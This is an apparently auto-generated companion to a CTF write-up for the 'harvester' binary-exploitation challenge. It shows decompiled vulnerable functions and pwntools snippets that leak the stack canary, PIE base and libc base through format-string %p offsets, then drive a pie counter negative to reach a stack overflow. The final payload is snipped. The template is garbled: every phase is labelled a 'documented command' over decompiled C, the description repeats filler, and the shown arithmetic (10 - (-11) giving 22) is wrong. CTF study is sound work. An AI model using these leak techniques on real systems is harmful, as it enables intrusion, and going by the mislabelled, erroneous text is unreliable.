# harvester

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D0C3671FF573377E`
> Repository: Hope0351/CTF-collection
> Original path: 01-pwn/archives/PwnLand/CTFs/CyberApocalypse2021/harvester/README.md
> Source: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/CTFs/CyberApocalypse2021/harvester/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** CTF Collection
**Difficulty:** 

## Description

Public ctf collection write-up for harvester.

## Concept

Public ctf collection write-up for harvester.

## Objective

Reproduce the documented solution for harvester and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```c
unsigned __int64 fight()
{
  __int64 buf[5]; // [rsp+0h] [rbp-30h] BYREF
  unsigned __int64 v2; // [rsp+28h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  buf[0] = 0LL;
  buf[1] = 0LL;
  buf[2] = 0LL;
  buf[3] = 0LL;
  printf("\x1B[1;36m");
  printstr("\nChoose weapon:\n");
  printstr(&unk_1138);
  read(0, buf, 5uLL);
  printstr("\nYour choice is: ");
  printf((const char *)buf);
  printf("\x1B[1;31m");
  printstr("\nYou are not strong enough to fight yet.\n");
  return __readfsqword(0x28u) ^ v2;
}
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```c
unsigned __int64 stare()
{
  char buf[40]; // [rsp+0h] [rbp-30h] BYREF
  unsigned __int64 v2; // [rsp+28h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  printf("\x1B[1;36m");
  printstr("\nYou try to find its weakness, but it seems invincible..");
  printstr("\nLooking around, you see something inside a bush.");
  printf("\x1B[1;32m");
  printstr(&unk_129A);
  if ( ++pie == 22 )
  {
    printf("\x1B[1;32m");
    printstr("\nYou also notice that if the Harvester eats too many pies, it falls asleep.");
    printstr("\nDo you want to feed it?\n> ");
    read(0, buf, 0x40uLL);
    printf("\x1B[1;31m");
    printstr("\nThis did not work as planned..\n");
  }
  return __readfsqword(0x28u) ^ v2;
}
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```c
unsigned __int64 inventory()
{
  int v1; // [rsp+0h] [rbp-10h] BYREF
  char buf[3]; // [rsp+5h] [rbp-Bh] BYREF
  unsigned __int64 v3; // [rsp+8h] [rbp-8h]

  v3 = __readfsqword(0x28u);
  v1 = 0;
  show_pies((unsigned int)pie);
  printstr("\nDo you want to drop some? (y/n)\n> ");
  read(0, buf, 2uLL);
  if ( buf[0] == 121 )
  {
    printstr("\nHow many do you want to drop?\n> ");
    __isoc99_scanf("%d", &v1);
    pie -= v1;
    if ( pie <= 0 )
    {
      printstr(&unk_1205);
      exit(1);
    }
    show_pies((unsigned int)pie);
  }
  return __readfsqword(0x28u) ^ v3;
}
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```py
fight("%11$p")
p.recvline()
p.recvuntil(": ")
canary = int(p.recv(18), 16)
fight("%20$p")
p.recvline()
p.recvuntil(": ")
elf.address = int(p.recv(14), 16) - 0x1000
fight("%21$p")
p.recvline()
p.recvuntil(": ")
libc.address = int(p.recv(14), 16) - libc.symbols['__libc_start_main'] - 0xe7

log.info(f"CANARY:   {hex(canary)}")
log.info(f"ELF   :   {hex(elf.address)}")
log.info(f"LIBC  :   {hex(libc.address)}")
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```py
>>> 10 - (-11)
>>> 22
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** def inventory():
	p.sendlineafter("> ", "2")
	p.sendlineafter("> ", "y")
	p.sendlineafter("> ", "-11")

[..snip..]

inventory()

## Source

- Repository: `Hope0351/CTF-collection`
- Path: `01-pwn/archives/PwnLand/CTFs/CyberApocalypse2021/harvester/README.md`
- Commit: `e11efb67c3cc20678541ccef948f8fdc52ea764d`
- URL: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/CTFs/CyberApocalypse2021/harvester/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
